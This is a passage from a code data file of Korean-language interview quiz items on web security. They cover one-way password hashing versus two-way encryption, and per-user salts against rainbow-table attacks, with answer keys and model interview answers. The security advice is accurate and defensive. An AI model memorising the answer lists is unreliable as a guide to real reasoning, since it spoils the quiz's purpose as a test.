- DB가 유출되더라도 원래 비밀번호를 알아낼 수 없어야 한다.
- 운영자(서버)도 원래 비밀번호를 되돌려 볼 수 있으면 안 된다.
- 로그인 시에는 입력값에 같은 변환을 적용해 저장된 값과 비교만 하면 된다.

(암호화는 키가 있으면 복호화해서 원문을 되돌릴 수 있는 양방향 방식이다)`,
    answers: ['해시', '해싱', '해시 함수', 'hash', 'hashing', '단방향 해시', '일방향 해시', '단방향 암호화'],
    explain: '해시는 단방향이라 원문 복원이 불가능하고, 암호화는 키로 복호화 가능한 양방향이에요. 비밀번호는 bcrypt, scrypt, Argon2 같은 느린 해시 + salt로 저장해요.\n면접 답변: 비밀번호는 복호화가 필요 없으므로 단방향 해시로 저장합니다. 이때 SHA-256 같은 빠른 해시보다 bcrypt처럼 의도적으로 느리고 salt가 내장된 알고리즘을 사용해 무차별 대입 공격에 대비합니다.',
  },
  {
    id: 'sec-salt', topic: 'Security · 암호화', prompt: TERM,
    code: String.raw`사용자 A, B가 모두 비밀번호를 "qwer1234"로 정했다.
그냥 SHA-256(password)로 저장하면 두 해시값이 똑같아지고,
미리 계산해 둔 해시 사전(레인보우 테이블)으로 쉽게 원문을 찾을 수 있다.

그래서 사용자마다 다른 랜덤 문자열을 만들어
hash(password + ( ? )) 형태로 저장하고, 이 랜덤값은 사용자 정보와 함께 보관한다.`,
    answers: ['솔트', 'salt', 'salting', '솔팅', '소금'],
    explain: '솔트는 같은 비밀번호라도 다른 해시값을 만들어 레인보우 테이블 공격을 무력화해요. 해시를 여러 번 반복하는 것은 키 스트레칭이에요.\n면접 답변: 솔트는 비밀번호에 덧붙이는 사용자별 랜덤 값으로, 같은 비밀번호라도 해시값이 달라지게 해 레인보우 테이블 공격을 막습니다. 여기에 해시를 여러 번 반복하는 키 스트레칭을 더해 무차별 대입 비용을 높이며, bcrypt는 이를 기본으로 제공합니다.',
  },
];

export const CS_WEB = [...network, ...web, ...security];
